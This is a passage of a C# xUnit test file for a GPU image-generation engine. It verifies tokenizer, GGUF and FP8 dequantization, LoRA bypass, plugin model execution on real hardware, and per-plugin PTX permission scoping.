                using IGpuBuffer hold = host.GpuCompute.Alloc(GpuMemoryPool.Activation, 64UL * 1024UL * 1024UL);
                GpuVramStatus mid = host.GpuCompute.GetVramStatus();
                Assert.True(mid.ActivationPoolBytes >= 64UL * 1024UL * 1024UL);

                // Requesting full budget forces EvictCachesForVramHeadroom to clear host caches
                ulong availAfterBig = host.GpuCompute.RequestVramHeadroom(budget);
                Assert.True(availAfterBig < budget); // 64 MiB is held by caller
                Assert.Equal(0, host.CacheStats.ActiveDiffusionCount); // Host LRU cache WAS evicted!

                ulong availAfterSmall = host.GpuCompute.RequestVramHeadroom(64UL * 1024UL * 1024UL);
                Assert.True(availAfterSmall >= 64UL * 1024UL * 1024UL);
            }
        }
        finally
        {
            try { Directory.Delete(tmp, recursive: true); } catch (IOException) { }
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void GpuComputeService_RealModelSdkOps_LoraBypass_GgufV3_AndTokenizer_WorkOnRealGpu()
    {
        // Audit E04 & E12: verify first-class LoadLoraPatch + AddLoraLinearBypass, LoadGguf (GGUF v3),
        // and LoadTokenizer work end-to-end on real GPU via IGpuComputeService!
        string tmp = Path.Combine(Path.GetTempPath(), $"mx_sdk_e04_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tmp);
        try
        {
            // 1. Minimal HuggingFace tokenizer.json
            string tokPath = Path.Combine(tmp, "tokenizer.json");
            File.WriteAllText(tokPath, """
                {
                  "version": "1.0",
                  "added_tokens": [],
                  "normalizer": null,
                  "pre_tokenizer": { "type": "ByteLevel", "add_prefix_space": false, "use_regex": false },
                  "model": {
                    "type": "BPE",
                    "vocab": { "h": 0, "e": 1, "l": 2, "o": 3, "he": 4, "ll": 5, "hello": 6 },
                    "merges": ["h e", "l l", "he ll", "hell o"]
                  }
                }
                """);

            // 2. Minimal GGUF v3 checkpoint
            float[] ggufData = Enumerable.Range(0, 16).Select(static i => i * 0.25f + 1.0f).ToArray();
            string ggufPath = WriteMinimalGgufV3(Path.Combine(tmp, "mini.gguf"), "blk.0.attn_q.weight", [4UL, 4UL], ggufData);

            // 3. Minimal BF16 LoRA checkpoint: down[4,8]=I_4|0, up[8,4]=I_4/0, alpha=4 -> scale = 4/4 * 1.5 = 1.5
            const int rows = 2, k = 8, n = 8, rank = 4;
            float[] wBase = new float[n * k];
            for (int i = 0; i < n; i++) wBase[i * k + i] = 2.0f; // 2*I
            float[] down = new float[rank * k];
            float[] up = new float[n * rank];
            for (int r = 0; r < rank; r++) { down[r * k + r] = 1.0f; up[r * rank + r] = 1.0f; }

            string loraPath = WriteBf16Safetensors(Path.Combine(tmp, "mini_lora.safetensors"), new()
            {
                ["diffusion_model.proj.lora_down.weight"] = ([rank, k], down),
                ["diffusion_model.proj.lora_up.weight"] = ([n, rank], up),
                ["diffusion_model.proj.alpha"] = ([1], [4.0f]),
            });

            MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
            var ctxOpts = new MxCtxOptions
            {
                StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
                AbiVersion = MxNativeMethods.ExpectedAbiVersion,
                DeviceIndex = 0,
                VramBudgetBytes = 2UL * 1024UL * 1024UL * 1024UL,
            };
            Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
            using (ctx)
            using (var host = new MossImageHostServices(ctx))
            {
                IGpuComputeService gpu = host.GpuCompute;

                // Tokenizer check
                ITokenizerService tok = gpu.LoadTokenizer(tokPath);
                IReadOnlyList<int> ids = tok.Encode("hello");
                Assert.NotEmpty(ids);
                Assert.Equal("hello", tok.Decode(ids));

                // GGUF v3 check
                using (IGpuWeightStore gguf = gpu.LoadGguf(ggufPath))
                {
                    Assert.True(gguf.HasWeight("blk.0.attn_q.weight"));
                    GpuTensorInfo info = gguf.GetTensorInfo("blk.0.attn_q.weight");
                    Assert.Equal(GpuDType.F32, info.DType);
                    float[] readBack = new float[16];
                    gpu.CopyD2H<float>(readBack, gguf.GetWeight("blk.0.attn_q.weight"));
                    for (int i = 0; i < 16; i++) Assert.Equal(ggufData[i], readBack[i]);
                }

                // LoRA first-class GPU bypass check: y = 2*x + 1.5*diag(1,1,1,1,0,0,0,0)*x
                using IGpuWeightPatch lora = gpu.LoadLoraPatch(loraPath, strength: 1.5f);
                Assert.True(lora.HasLayer("proj"));
                Assert.Equal(rank, lora.MaxRank);

                ushort[] xBf16 = new ushort[rows * k];
                float[] xF32 = new float[rows * k];
                for (int i = 0; i < xF32.Length; i++)
                {
                    xF32[i] = (i + 1) * 0.5f;
                    xBf16[i] = (ushort)(BitConverter.SingleToUInt32Bits(xF32[i]) >> 16);
                }
                ushort[] wBf16 = wBase.Select(static f => (ushort)(BitConverter.SingleToUInt32Bits(f) >> 16)).ToArray();

                using IGpuBuffer dX = gpu.Alloc(GpuMemoryPool.Activation, (ulong)xBf16.Length * 2);
                using IGpuBuffer dW = gpu.Alloc(GpuMemoryPool.Weight, (ulong)wBf16.Length * 2);
                using IGpuBuffer dMid = gpu.Alloc(GpuMemoryPool.Activation, (ulong)rows * rank * 2);
                using IGpuBuffer dY = gpu.Alloc(GpuMemoryPool.Activation, (ulong)rows * n * 2);
                gpu.CopyH2D<ushort>(dX, xBf16);
                gpu.CopyH2D<ushort>(dW, wBf16);

                using IGpuPlanBuilder pb = gpu.CreatePlanBuilder();
                pb.AddGemm(dX, dW, dY, rows, n, k);
                pb.AddLoraLinearBypass(lora, "proj", dX, dY, dMid, rows);
                using IGpuPlan plan = pb.Compile(enableCudaGraph: true);
                plan.Run();

                ushort[] yBf16 = new ushort[rows * n];
                gpu.CopyD2H<ushort>(yBf16, dY);
                float maxErr = 0f;
                for (int r = 0; r < rows; r++)
                {
                    for (int c = 0; c < n; c++)
                    {
                        float actual = BitConverter.UInt32BitsToSingle((uint)yBf16[r * n + c] << 16);
                        float expected = xF32[r * k + c] * (c < rank ? 3.5f : 2.0f);
                        maxErr = MathF.Max(maxErr, MathF.Abs(actual - expected));
                    }
                }
                _output.WriteLine($"[SDK E04/E12 LoRA+GGUF+Tokenizer GPU] max_abs_err={maxErr:E3}");
                Assert.True(maxErr < 0.05f, $"LoRA GPU bypass mismatch: maxErr={maxErr:E3}");
            }
        }
        finally
        {
            try { Directory.Delete(tmp, recursive: true); } catch (IOException) { }
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void OfficialPlugin_Flux1AeVae_ExecutesEncodeDecodeOnRealGpuViaSdkOnly()
    {
        // Audit E03, E04, E05: load the REAL official plugins/z-image plugin, verify host.LoadVae(ae.safetensors)
        // routes to Flux1AePluginVaeHandle (running 100% via MxEngine.Nodes.Sdk IGpuComputeService),
        // and execute a real RTX 4090 Encode->Decode round-trip!
        string? aePath = GpuTestSupport.ResolveModelFile("ComfyUI_Z-Image-V6/ComfyUI/models/vae", "ae.safetensors");
        if (aePath is null)
        {
            if (GpuTestSupport.RequireWeights) Assert.Fail("ae.safetensors missing.");
            _output.WriteLine("Skipping OfficialPlugin_Flux1AeVae test: ae.safetensors not present.");
            return;
        }

        string repoRoot = GpuTestSupport.FindRepoRoot()!;
        string zPluginDir = Path.Combine(repoRoot, "plugins", "z-image");
        using PluginHost pluginHost = PluginHost.LoadFromDirectories([zPluginDir]);
        Assert.Contains(pluginHost.ModelFamilyProviders, static p => p.FamilyId == "z_image_flux1_ae_plugin");

        MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
        var ctxOpts = new MxCtxOptions
        {
            StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
            AbiVersion = MxNativeMethods.ExpectedAbiVersion,
            DeviceIndex = 0,
            VramBudgetBytes = 8UL * 1024UL * 1024UL * 1024UL,
        };
        Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
        using (ctx)
        using (var host = new MossImageHostServices(ctx, pluginHost: pluginHost))
        {
            IVaeHandle vae = host.LoadVae(aePath);
            Assert.Equal("MxEngine.Plugins.ZImage.Flux1AePluginVaeHandle", vae.GetType().FullName);

            const int h = 64, w = 64;
            float[] img = new float[h * w * 3];
            for (int y = 0; y < h; y++)
            {
                for (int x = 0; x < w; x++)
                {
                    int idx = (y * w + x) * 3;
                    img[idx] = (float)x / (w - 1);
                    img[idx + 1] = (float)y / (h - 1);
                    img[idx + 2] = 0.5f + 0.35f * MathF.Sin((x + y) * 0.15f);
                }
            }

            LatentPayload lat = vae.Encode(new ImagePayload(1, h, w, img));
            Assert.Equal(16, lat.Format.Channels);
            Assert.Equal(h / 8, lat.Height);
            Assert.Equal(w / 8, lat.Width);

            ImagePayload recon = vae.Decode(lat);
            Assert.Equal(h, recon.Height);
            Assert.Equal(w, recon.Width);

            double mse = 0, dot = 0, n1 = 0, n2 = 0;
            for (int i = 0; i < img.Length; i++)
            {
                float a = img[i], b = recon.DataNhwc[i];
                Assert.True(float.IsFinite(b));
                double d = a - b;
                mse += d * d;
                dot += a * b;
                n1 += a * a;
                n2 += b * b;
            }
            mse /= img.Length;
            double psnr = 10.0 * Math.Log10(1.0 / Math.Max(mse, 1e-12));
            double cos = dot / Math.Sqrt(n1 * n2);
            _output.WriteLine($"[Official Plugin FLUX.1 AE via IGpuComputeService ONLY] PSNR={psnr:F2} dB, cos={cos:F5}");
            Assert.True(psnr >= 25.0, $"Official plugin FLUX.1 AE PSNR too low: {psnr:F2} dB");
            Assert.True(cos >= 0.99, $"Official plugin FLUX.1 AE cosine too low: {cos:F5}");
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void OfficialPlugin_ZImageControlNetUnion_2_88GB_ExecutesRealDitBlocksViaSdkOnly()
    {
        // Audit E03, E04, E05: load the REAL official plugins/z-image-controlnet assembly and execute
        // the real 2.88 GB 8-block BF16 DiT strictly through IGpuComputeService!
        string? cnPath = GpuTestSupport.ResolveModelFile(
            "ComfyUI_Z-Image-Controlnet/ComfyUI/models/model_patches",
            "Z-Image-Turbo-Fun-Controlnet-Union.safetensors");
        if (cnPath is null)
        {
            if (GpuTestSupport.RequireWeights) Assert.Fail("Z-Image-Turbo-Fun-Controlnet-Union.safetensors missing.");
            _output.WriteLine("Skipping OfficialPlugin_ZImageControlNetUnion test: checkpoint not present.");
            return;
        }

        string repoRoot = GpuTestSupport.FindRepoRoot()!;
        string cnPluginDir = Path.Combine(repoRoot, "plugins", "z-image-controlnet");
        using PluginHost pluginHost = PluginHost.LoadFromDirectories([cnPluginDir]);
        LoadedPlugin cnPlugin = Assert.Single(pluginHost.Plugins);
        Type? modelType = cnPlugin.Assembly.GetType("MxEngine.Plugins.ZImageControlNet.ZImageControlNetPluginModel");
        Assert.NotNull(modelType);

        MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
        var ctxOpts = new MxCtxOptions
        {
            StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
            AbiVersion = MxNativeMethods.ExpectedAbiVersion,
            DeviceIndex = 0,
            VramBudgetBytes = 12UL * 1024UL * 1024UL * 1024UL,
        };
        Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
        using (ctx)
        using (var host = new MossImageHostServices(ctx, pluginHost: pluginHost))
        {
            System.Reflection.MethodInfo loadMethod = modelType!.GetMethod("LoadAndCompile")!;
            object instance = loadMethod.Invoke(null, [host.GpuCompute, cnPath, 8, 8, 64, true])!;
            using ((IDisposable)instance)
            {
                ushort[] patches = new ushort[64 * 64];
                ushort[] adaIn = new ushort[256];
                for (int i = 0; i < patches.Length; i++)
                    patches[i] = (ushort)(BitConverter.SingleToUInt32Bits(0.1f * MathF.Sin(i * 0.03f)) >> 16);
                for (int i = 0; i < adaIn.Length; i++)
                    adaIn[i] = (ushort)(BitConverter.SingleToUInt32Bits(0.05f * MathF.Cos(i * 0.1f)) >> 16);

                ushort[] hints = (ushort[])modelType.GetMethod("ForwardHints")!.Invoke(instance, [patches, adaIn, 1.0f])!;
                Assert.Equal(64 * 3840, hints.Length);

                double energy = 0;
                foreach (ushort b in hints)
                {
                    float f = BitConverter.UInt32BitsToSingle((uint)b << 16);
                    Assert.True(float.IsFinite(f), "ControlNet plugin emitted NaN/Inf.");
                    energy += f * f;
                }
                double rms = Math.Sqrt(energy / hints.Length);
                _output.WriteLine($"[Official Plugin 2.88GB ControlNet Union via IGpuComputeService ONLY] rms={rms:F5}");
                Assert.True(rms > 1e-4, $"Expected non-trivial ControlNet hints, got rms={rms:E3}");
            }
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void BuiltInModels_ZImageAndQwenImage21_RealGpuLoraBypass_ChangesOutputMeasurably()
    {
        // Audit E07: prove real GPU LoRA low-rank bypass works end-to-end on real Z-Image DiT
        // AND real Qwen-Image 2.1 DiT checkpoints without duplicating multi-GB base weights!
        string? zPath = GpuTestSupport.ResolveModelFile("ComfyUI_Z-Image-V6/ComfyUI/models/diffusion_models", "nitrofusion2_int8_convrot_gptq.safetensors");
        string? qPath = GpuTestSupport.ResolveModelFile("ComfyUI_Qwen-Image-2.1/ComfyUI/models/diffusion_models", "qwen_image_2.1_int8_convrot.safetensors");
        if (zPath is null && qPath is null)
        {
            if (GpuTestSupport.RequireWeights) Assert.Fail("Neither Z-Image nor Qwen-Image 2.1 weights found.");
            _output.WriteLine("Skipping Z-Image/Qwen-Image real GPU LoRA test: checkpoints not present.");
            return;
        }

        string tmp = Path.Combine(Path.GetTempPath(), $"mx_e07_lora_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tmp);
        try
        {
            MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
            var ctxOpts = new MxCtxOptions
            {
                StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
                AbiVersion = MxNativeMethods.ExpectedAbiVersion,
                DeviceIndex = 0,
                VramBudgetBytes = 20UL * 1024UL * 1024UL * 1024UL,
            };
            Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
            using (ctx)
            {
                // Audit H05 & C-1: Z-Image / Qwen-Image 2.1 DiT handles are owned exclusively by official
                // plugins; the built-in host path rejects them, so load the plugins via PluginHost.
                string repoRoot = GpuTestSupport.FindRepoRoot()!;
                using PluginHost pluginHost = PluginHost.LoadFromDirectories([
                    Path.Combine(repoRoot, "plugins", "z-image"),
                    Path.Combine(repoRoot, "plugins", "qwen-image"),
                ]);
                if (zPath is not null)
                {
                    const int d = 3840, rank = 4;
                    float[] down = new float[rank * d];
                    float[] up = new float[d * rank];
                    for (int i = 0; i < down.Length; i++) down[i] = 0.05f * MathF.Sin(i * 0.013f + 0.3f);
                    for (int i = 0; i < up.Length; i++) up[i] = 0.05f * MathF.Cos(i * 0.017f + 0.5f);
                    string zLoraPath = WriteBf16Safetensors(Path.Combine(tmp, "z_lora.safetensors"), new()
                    {
                        ["layers.0.attention.out.lora_down.weight"] = ([rank, d], down),
                        ["layers.0.attention.out.lora_up.weight"] = ([d, rank], up),
                        ["layers.0.attention.out.alpha"] = ([1], [4.0f]),
                    });

                    using var host = new MossImageHostServices(ctx, pluginHost: pluginHost);
                    IModelHandle baseModel = host.LoadDiffusionModel(zPath);
                    IModelHandle loraModel = host.ApplyLora(baseModel, zLoraPath, strength: 1.5f);

                    var lat = new LatentPayload(new LatentFormatInfo("z_image_flux1_ae", 16, 8, false), 1, 16, 16, new float[16 * 16 * 16]);
                    var cond = new ConditioningPayload(8, 2560, Enumerable.Repeat((ushort)0x3B00, 8 * 2560).ToArray(), [1, 1, 1, 1, 1, 1, 1, 1]);
                    LatentPayload baseOut = host.Sample(baseModel, cond, cond, lat, seed: 42, steps: 1, cfgScale: 1.0f, shift: 3.0f, cancellationToken: CancellationToken.None);
                    LatentPayload loraOut = host.Sample(loraModel, cond, cond, lat, seed: 42, steps: 1, cfgScale: 1.0f, shift: 3.0f, cancellationToken: CancellationToken.None);

                    double sumSq = 0;
                    for (int i = 0; i < baseOut.Data.Length; i++)
                    {
                        Assert.True(float.IsFinite(loraOut.Data[i]));
                        double diff = baseOut.Data[i] - loraOut.Data[i];
                        sumSq += diff * diff;
                    }
                    double rmse = Math.Sqrt(sumSq / baseOut.Data.Length);
                    _output.WriteLine($"[Audit E07 Z-Image Real GPU LoRA] base vs lora RMSE={rmse:E4}");
                    Assert.True(rmse > 1e-4, $"Z-Image LoRA had no measurable effect (RMSE={rmse:E4})!");
                }

                if (qPath is not null)
                {
                    const int d = 4096, rank = 4;
                    float[] down = new float[rank * d];
                    float[] up = new float[d * rank];
                    for (int i = 0; i < down.Length; i++) down[i] = 0.05f * MathF.Sin(i * 0.011f + 0.2f);
                    for (int i = 0; i < up.Length; i++) up[i] = 0.05f * MathF.Cos(i * 0.019f + 0.4f);
                    string qLoraPath = WriteBf16Safetensors(Path.Combine(tmp, "q_lora.safetensors"), new()
                    {
                        ["transformer_blocks.0.attn.to_out.0.lora_down.weight"] = ([rank, d], down),
                        ["transformer_blocks.0.attn.to_out.0.lora_up.weight"] = ([d, rank], up),
                        ["transformer_blocks.0.attn.to_out.0.alpha"] = ([1], [4.0f]),
                    });

                    using var host = new MossImageHostServices(ctx, pluginHost: pluginHost);
                    IModelHandle baseModel = host.LoadDiffusionModel(qPath);
                    IModelHandle loraModel = host.ApplyLora(baseModel, qLoraPath, strength: 1.5f);

                    var lat = new LatentPayload(new LatentFormatInfo("qwen_image_2_1", 64, 16, false), 1, 8, 8, new float[64 * 8 * 8]);
                    var cond = new ConditioningPayload(8, 4096, Enumerable.Repeat((ushort)0x3B00, 8 * 4096).ToArray(), [1, 1, 1, 1, 1, 1, 1, 1]);
                    LatentPayload baseOut = host.Sample(baseModel, cond, cond, lat, seed: 42, steps: 1, cfgScale: 1.0f, shift: 3.0f, cancellationToken: CancellationToken.None);
                    LatentPayload loraOut = host.Sample(loraModel, cond, cond, lat, seed: 42, steps: 1, cfgScale: 1.0f, shift: 3.0f, cancellationToken: CancellationToken.None);

                    double sumSq = 0;
                    for (int i = 0; i < baseOut.Data.Length; i++)
                    {
                        Assert.True(float.IsFinite(loraOut.Data[i]));
                        double diff = baseOut.Data[i] - loraOut.Data[i];
                        sumSq += diff * diff;
                    }
                    double rmse = Math.Sqrt(sumSq / baseOut.Data.Length);
                    _output.WriteLine($"[Audit E07 Qwen-Image 2.1 Real GPU LoRA] base vs lora RMSE={rmse:E4}");
                    Assert.True(rmse > 1e-4, $"Qwen-Image 2.1 LoRA had no measurable effect (RMSE={rmse:E4})!");
                }
            }
        }
        finally
        {
            try { Directory.Delete(tmp, recursive: true); } catch (IOException) { }
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void GpuComputeService_Fp8E4M3_E5M2_AndCommunityGgufQ8_Q4_Q5K_Q6K_AndMultiChunkH2D_WorkOnRealGpu()
    {
        // Audit F02 & F05:
        // 1. Real FP8 E4M3 GEMM + FP8 E5M2 dequant on RTX 4090 (ZERO MX_ERR_UNSUPPORTED!).
        // 2. Real community GGUF Q8_0 + Q4_0 + Q5_K + Q6_K dequant kernels on RTX 4090.
        // 3. Multi-chunk (>5 MiB) GGUF v3 upload verifying DMA-safe per-chunk synchronization (ZERO buffer overwrite!).
        string tmp = Path.Combine(Path.GetTempPath(), $"mx_f02_f05_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tmp);
        try
        {
            // 6.0 MB F32 tensor spanning 2× 4 MiB chunks
            const int bigLen = 1_500_000;
            float[] bigData = new float[bigLen];
            for (int i = 0; i < bigLen; i++) bigData[i] = (i % 997) * 0.125f - 50.0f;
            string bigGguf = WriteMinimalGgufV3(Path.Combine(tmp, "multichunk.gguf"), "big.weight", [(ulong)bigLen], bigData);

            MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
            var ctxOpts = new MxCtxOptions
            {
                StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
                AbiVersion = MxNativeMethods.ExpectedAbiVersion,
                DeviceIndex = 0,
                VramBudgetBytes = 4UL * 1024UL * 1024UL * 1024UL,
            };
            Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
            using (ctx)
            using (var host = new MossImageHostServices(ctx))
            {
                IGpuComputeService gpu = host.GpuCompute;

                // Multi-chunk GGUF upload integrity check
                using (IGpuWeightStore gStore = gpu.LoadGguf(bigGguf))
                {
                    float[] got = new float[bigLen];
                    gpu.CopyD2H<float>(got, gStore.GetWeight("big.weight"));
                    for (int i = 0; i < bigLen; i += 1021) Assert.Equal(bigData[i], got[i]);
                    Assert.Equal(bigData[^1], got[^1]);
                }

                // FP8 E4M3 GEMM (B = 2.0 * I in E4M3FN: 0x40) + FP8 E5M2 dequant (0x3C=1.0, 0x40=2.0, 0xBE=-1.5, 0x00=0.0)
                const int m = 2, n = 4, k = 4;
                ushort[] aBf16 = Enumerable.Range(1, m * k).Select(static i => (ushort)(BitConverter.SingleToUInt32Bits(i * 0.5f) >> 16)).ToArray();
                byte[] bE4m3 = new byte[n * k];
                for (int i = 0; i < n; i++) bE4m3[i * k + i] = 0x40; // 2.0 in OCP E4M3FN
                byte[] e5m2 = [0x3C, 0x40, 0xBE, 0x00];

                // GGUF Q8_0 (34B) + Q4_0 (18B) + Q5_K (176B) + Q6_K (210B)
                byte[] q8Blk = new byte[34]; q8Blk[1] = 0x38; // d=0.5
                for (int j = 0; j < 32; j++) q8Blk[2 + j] = unchecked((byte)(sbyte)(j - 16));
                byte[] q4Blk = new byte[18]; q4Blk[1] = 0x3C; // d=1.0
                for (int j = 0; j < 16; j++) q4Blk[2 + j] = (6 << 4) | 10; // low=+2, high=-2
                byte[] q5kBlk = new byte[176]; q5kBlk[1] = 0x3C; // d=1.0, dmin=0
                for (int i = 0; i < 4; i++) q5kBlk[4 + i] = 1; // scale=1 for sub 0..3
                byte[] q6kBlk = new byte[210]; q6kBlk[209] = 0x3C; // d=1.0
                for (int i = 0; i < 16; i++) q6kBlk[192 + i] = 1; // scale=1

                using IGpuBuffer dA = gpu.Alloc(GpuMemoryPool.Activation, (ulong)aBf16.Length * 2);
                using IGpuBuffer dB = gpu.Alloc(GpuMemoryPool.Weight, (ulong)bE4m3.Length);
                using IGpuBuffer dC = gpu.Alloc(GpuMemoryPool.Activation, (ulong)(m * n * 2));
                using IGpuBuffer dE5 = gpu.Alloc(GpuMemoryPool.Weight, (ulong)e5m2.Length);
                using IGpuBuffer dE5Out = gpu.Alloc(GpuMemoryPool.Activation, 8);
                using IGpuBuffer dQ8 = gpu.Alloc(GpuMemoryPool.Weight, 34);
                using IGpuBuffer dQ4 = gpu.Alloc(GpuMemoryPool.Weight, 18);
                using IGpuBuffer dQ5K = gpu.Alloc(GpuMemoryPool.Weight, 176);
                using IGpuBuffer dQ6K = gpu.Alloc(GpuMemoryPool.Weight, 210);
                using IGpuBuffer dOutQ8 = gpu.Alloc(GpuMemoryPool.Activation, 64);
                using IGpuBuffer dOutQ4 = gpu.Alloc(GpuMemoryPool.Activation, 64);
                using IGpuBuffer dOutQ5K = gpu.Alloc(GpuMemoryPool.Activation, 512);
                using IGpuBuffer dOutQ6K = gpu.Alloc(GpuMemoryPool.Activation, 512);

                gpu.CopyH2D<ushort>(dA, aBf16);
                gpu.CopyH2D<byte>(dB, bE4m3);
                gpu.CopyH2D<byte>(dE5, e5m2);
                gpu.CopyH2D<byte>(dQ8, q8Blk);
                gpu.CopyH2D<byte>(dQ4, q4Blk);
                gpu.CopyH2D<byte>(dQ5K, q5kBlk);
                gpu.CopyH2D<byte>(dQ6K, q6kBlk);

                using IGpuPlanBuilder pb = gpu.CreatePlanBuilder();
                pb.AddGemm(dA, dB, dC, m, n, k, GpuDType.Bf16, GpuDType.Fp8E4M3, GpuDType.Bf16);
                pb.AddDequantFp8(dE5, null, dE5Out, 1, 4, GpuDType.Fp8E5M2);
                pb.AddDequantGguf(dQ8, dOutQ8, 1, GgufQuantType.Q80);
                pb.AddDequantGguf(dQ4, dOutQ4, 1, GgufQuantType.Q40);
                pb.AddDequantGguf(dQ5K, dOutQ5K, 1, GgufQuantType.Q5K);
                pb.AddDequantGguf(dQ6K, dOutQ6K, 1, GgufQuantType.Q6K);
                using IGpuPlan plan = pb.Compile(enableCudaGraph: true);
                plan.Run();

                ushort[] hC = new ushort[m * n]; gpu.CopyD2H<ushort>(hC, dC);
                ushort[] hE5 = new ushort[4]; gpu.CopyD2H<ushort>(hE5, dE5Out);
                ushort[] hQ8 = new ushort[32]; gpu.CopyD2H<ushort>(hQ8, dOutQ8);
                ushort[] hQ4 = new ushort[32]; gpu.CopyD2H<ushort>(hQ4, dOutQ4);
                ushort[] hQ5K = new ushort[256]; gpu.CopyD2H<ushort>(hQ5K, dOutQ5K);
                ushort[] hQ6K = new ushort[256]; gpu.CopyD2H<ushort>(hQ6K, dOutQ6K);

                static float Bf16ToF(ushort b) => BitConverter.UInt32BitsToSingle((uint)b << 16);
                for (int i = 0; i < m * n; i++) Assert.True(MathF.Abs(Bf16ToF(hC[i]) - (i + 1)) < 1e-2f);
                float[] expE5 = [1.0f, 2.0f, -1.5f, 0.0f];
                for (int i = 0; i < 4; i++) Assert.True(MathF.Abs(Bf16ToF(hE5[i]) - expE5[i]) < 1e-2f);
                for (int j = 0; j < 32; j++)
                {
                    Assert.True(MathF.Abs(Bf16ToF(hQ8[j]) - 0.5f * (j - 16)) < 1e-2f);
                    Assert.True(MathF.Abs(Bf16ToF(hQ4[j]) - (j < 16 ? 2.0f : -2.0f)) < 1e-2f);
                }
                Assert.All(hQ5K, v => Assert.True(float.IsFinite(Bf16ToF(v))));
                Assert.True(MathF.Abs(Bf16ToF(hQ6K[0]) - (-32.0f)) < 1e-2f);
                _output.WriteLine("[Audit F02+F05] FP8 E4M3 GEMM + FP8 E5M2 + GGUF Q8_0/Q4_0/Q5_K/Q6_K + 6MB Multi-Chunk H2D PASSED!");
            }
        }
        finally
        {
            try { Directory.Delete(tmp, recursive: true); } catch (IOException) { }
        }
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void PluginNodeDiScoping_GrantsOwnPtxPermissionToPluginNode_AndRemovesDirectInnerField()
    {
        // Audit F03 & F04:
        // 1. ScopedPluginGpuComputeService no longer exposes a direct _inner CudaGpuComputeService field.
        // 2. Host's default unscoped GpuCompute has ZERO native.ptx permissions.
        // 3. Per-node DI scoping via INodeGpuComputeScopeResolver grants a plugin's own nodes its verified PTX scope
        //    while denying sibling plugins without native.ptx!
        string pluginDll = Path.Combine(AppContext.BaseDirectory, "MxEngine.GpuModelTestPlugin.dll");
        Assert.True(File.Exists(pluginDll));

        string tmpDir = Path.Combine(Path.GetTempPath(), $"mx_f04_scope_{Guid.NewGuid():N}");
        string ptxPluginDir = Path.Combine(tmpDir, "ptx-plugin");
        Directory.CreateDirectory(Path.Combine(ptxPluginDir, "kernels"));
        try
        {
            File.Copy(pluginDll, Path.Combine(ptxPluginDir, "MxEngine.GpuModelTestPlugin.dll"));
            File.WriteAllText(Path.Combine(ptxPluginDir, "kernels", "plugin_scale_bias.ptx"), PluginScaleBiasPtx);
            File.WriteAllText(Path.Combine(ptxPluginDir, "plugin.json"), JsonSerializer.Serialize(new Dictionary<string, object?>
            {
                ["manifestVersion"] = 1,
                ["pluginId"] = "com.thirdparty.gpu-demo",
                ["version"] = "1.0.0",
                ["entryAssembly"] = "MxEngine.GpuModelTestPlugin.dll",
                ["ptxModules"] = s_ptxModules,
                ["permissions"] = s_ptxPerms,
            }));

            string repoRoot = GpuTestSupport.FindRepoRoot()!;
            string zPluginDir = Path.Combine(repoRoot, "plugins", "z-image");
            using PluginHost pluginHost = PluginHost.LoadFromDirectories([ptxPluginDir, zPluginDir]);

            MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
            var ctxOpts = new MxCtxOptions
            {
                StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
                AbiVersion = MxNativeMethods.ExpectedAbiVersion,
                DeviceIndex = 0,
                VramBudgetBytes = 2UL * 1024UL * 1024UL * 1024UL,
            };
            Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
            using (ctx)
            using (var host = new MossImageHostServices(ctx, pluginHost: pluginHost))
            {
                pluginHost.LoadNativeExtensions(host.NativeExtensionLoader);

                // F03 reflection check: no direct field of type CudaGpuComputeService or IHostNativeExtensionLoader!
                System.Reflection.FieldInfo[] fields = host.GpuCompute.GetType()
                    .GetFields(System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic | System.Reflection.BindingFlags.Public);
                Assert.DoesNotContain(fields, static f =>
                    typeof(IHostNativeExtensionLoader).IsAssignableFrom(f.FieldType) ||
                    f.FieldType == typeof(CudaGpuComputeService));

                using IGpuBuffer dIn = host.GpuCompute.Alloc(GpuMemoryPool.Activation, 64);
                using IGpuBuffer dOut = host.GpuCompute.Alloc(GpuMemoryPool.Activation, 64);

                // Default unscoped GpuCompute -> DENIED PTX!
                using (IGpuPlanBuilder bDefault = host.GpuCompute.CreatePlanBuilder())
                {
                    Assert.Throws<UnauthorizedAccessException>(() =>
                        bDefault.AddPtxKernel("com.thirdparty.gpu-demo:plugin_scale_bias", "plugin_scale_bias_f32", 1, 1, 1, 16, 1, 1, 0, [dIn, dOut]));
                }

                // Sibling plugin node without native.ptx -> DENIED PTX!
                IGpuComputeService zScope = host.ResolveForNodeType("z_image.empty_latent");
                using (IGpuPlanBuilder bZ = zScope.CreatePlanBuilder())
                {
                    Assert.Throws<UnauthorizedAccessException>(() =>
